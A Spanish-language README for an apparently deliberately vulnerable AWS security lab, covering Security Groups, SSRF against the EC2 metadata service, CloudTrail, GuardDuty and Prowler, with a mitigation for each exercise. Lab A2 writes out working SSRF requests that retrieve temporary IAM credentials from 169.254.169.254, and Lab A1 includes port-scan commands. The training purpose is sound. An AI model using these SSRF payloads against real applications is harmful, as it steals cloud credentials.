# Labs en AWS

Despliegue del lab en una EC2 y ejercicios de seguridad específicos de AWS:
Security Groups (firewall), IMDSv1 vs IMDSv2, CloudTrail y GuardDuty.

> **Costo:** usa instancia `t2.micro`/`t3.micro` (free tier). **Apaga o termina la
> instancia al terminar** (sección Limpieza). Nunca expongas esto con datos reales.

## 0. Despliegue

> **Opción automatizada (recomendada):** `terraform/aws` crea la EC2, el Security Group,
> el rol IAM y el toggle de IMDSv2 como código — ver [../terraform/README.md](../terraform/README.md).
> Los labs de abajo asumen despliegue manual para que entiendas cada pieza; con Terraform,
> los cambios de firewall e IMDS se hacen con variables (`open_app_ports`, `imdsv2_required`).

1. Lanza una EC2: Amazon Linux 2023 (o Ubuntu), `t3.micro`.
2. Security Group inicial: permite solo SSH (22) desde tu IP.
3. En la instancia:

```bash
sudo dnf install -y docker && sudo systemctl enable --now docker
sudo usermod -aG docker $USER && newgrp docker
sudo curl -L https://github.com/docker/compose/releases/latest/download/docker-compose-linux-x86_64 \
  -o /usr/local/lib/docker/cli-plugins/docker-compose && sudo chmod +x /usr/local/lib/docker/cli-plugins/docker-compose

git clone <este-repo> && cd hat-security-roadmap/lab
cp .env.example .env
docker compose up --build -d
```

4. Abre el puerto 8080 en el Security Group (solo tu IP) y entra a `http://<ip-publica>:8080`.

## Lab A1 — Security Groups como firewall (el clásico)

**Idea:** los puertos 8001-8005 están publicados en la VM. Controla su exposición con el SG.

1. Desde tu máquina local: `curl http://<ip>:8001/healthz` → falla (SG no lo permite). 
2. Abre 8001-8005 en el SG a `0.0.0.0/0` (¡mal, a propósito!) y repite → responden todos.
3. Escanea desde fuera: `python lab/simulations/port_scan.py --hosts <ip> --ports 8001-8005`
   (o `nmap -p 8001-8005 <ip>`).
4. **Corrige:** borra las reglas y deja solo 8080 (y 22 desde tu IP). Re-escanea → cerrados.

**Qué aprendes:** el SG es un firewall con estado a nivel instancia; "publicado en Docker"
≠ "expuesto a Internet" solo si el SG lo bloquea. En modo hardened del diseño, solo el
gateway (8080) debería ser alcanzable.

**Detección:** GuardDuty detecta escaneos de puertos contra tu instancia
(finding `Recon:EC2/Portscan`) — revisa la consola tras el escaneo (puede tardar minutos).

## Lab A2 — SSRF e IMDSv1 vs IMDSv2

1. Asigna a la instancia un **rol IAM** (p. ej. uno con `AmazonS3ReadOnlyAccess`).
2. Asegúrate de que IMDSv1 esté habilitado: en la consola EC2 → Actions →
   Instance settings → *Modify instance metadata options* → IMDSv2: **Optional**.
3. Explotación desde el SSRF de catalog:

```bash
# desde tu máquina, contra la IP pública (o dentro de la VM)
curl 'http://<ip>:8080/api/catalog/fetch?url=http://169.254.169.254/latest/meta-data/'
curl 'http://<ip>:8080/api/catalog/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/'
# copia el nombre del rol y luego:
curl 'http://<ip>:8080/api/catalog/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<NOMBRE_ROL>'
```

→ Obtienes `AccessKeyId`, `SecretAccessKey` y `Token` temporales. **Eso es una brecha real.**

4. **Mitiga:** *Modify instance metadata options* → IMDSv2: **Required**.
   Repite el ataque → falla: IMDSv2 exige un token obtenido con `PUT` y el SSRF solo hace GET.

```bash
# verificación manual de IMDSv2 (dentro de la VM)
TOKEN=$(curl -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token)
curl -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/
```

**Qué aprendes:** por qué IMDSv2 es la mitigación estándar de SSRF-against-metadata
y por qué el modo hardened de catalog también bloquea `169.254.0.0/16`.

## Lab A3 — CloudTrail: quién hizo qué

1. Abre CloudTrail → Event history (región de la instancia).
2. Filtra por tu usuario: verás `RunInstances`, `AuthorizeSecurityGroupIngress`
   (¡tus propios cambios del Lab A1 quedan auditados!), `ModifyInstanceMetadataOptions`...
3. Ejercicio: localiza el evento exacto en que abriste 8001-8005 y quién lo hizo.

**Qué aprendes:** CloudTrail registra todas las llamadas a la API = evidencia forense
de cambios de configuración (el "Activity Log" de AWS).

## Lab A4 — GuardDuty (opcional, free tier 30 días)

1. Activa GuardDuty (un clic, trial gratuito).
2. Genera señales: escaneos de puertos desde fuera (Lab A1), fuerza bruta SSH,
   llamadas API desde IPs raras.
3. Revisa los findings: `Recon:EC2/Portscan`, `UnauthorizedAccess:...`, etc.

## Lab A5 — Auditoría de postura con Prowler

```bash
pipx install prowler  # o pip install prowler
prowler aws --region us-east-1   # con tus credenciales configuradas
```

Compara los findings de IAM/red con lo que practicaste en los labs.

## Limpieza (importante)

```bash
docker compose down -v
```
- Termina (o al menos detén) la instancia EC2.
- Borra el Security Group y desasigna el rol IAM si los creaste solo para el lab.
- Desactiva GuardDuty si no lo vas a usar (evita cargos tras el trial).
